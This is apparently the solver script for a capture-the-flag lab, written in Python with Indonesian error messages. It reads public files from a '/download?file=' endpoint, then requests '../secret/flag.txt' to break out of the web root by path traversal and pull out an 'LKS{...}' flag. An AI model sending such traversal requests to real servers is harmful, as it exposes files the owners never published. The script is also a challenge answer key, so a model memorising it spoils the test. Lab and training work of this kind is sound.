"""Read the public files, then escape the web root with path traversal."""

from __future__ import annotations

import re
import sys
import urllib.parse
import urllib.request
from pathlib import Path

import yaml

CHALLENGE_DIR = Path(__file__).resolve().parents[1]
TARGET = yaml.safe_load((CHALLENGE_DIR / "challenge.yml").read_text(encoding="utf-8"))["lab"]["target"].rstrip("/")


def fetch(name: str) -> str:
    url = f"{TARGET}/download?{urllib.parse.urlencode({'file': name})}"
    return urllib.request.urlopen(url, timeout=8).read().decode("utf-8", "replace")


def extract_flag() -> str:
    welcome = fetch("welcome.txt")
    guide = fetch("manuals/guide.txt")
    if "File Shelf" not in welcome or "PANDUAN" not in guide:
        raise ValueError("File publik tidak dapat dibaca dengan benar.")

    escaped = fetch("../secret/flag.txt")
    match = re.search(r"LKS\{[^}]+\}", escaped)
    if not match:
        raise ValueError("Flag tidak ditemukan setelah path traversal.")
    return match.group(0)


def main() -> int:
    try:
        print(extract_flag())
    except Exception as exc:  # noqa: BLE001
        print(f"Verifier gagal: {exc}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
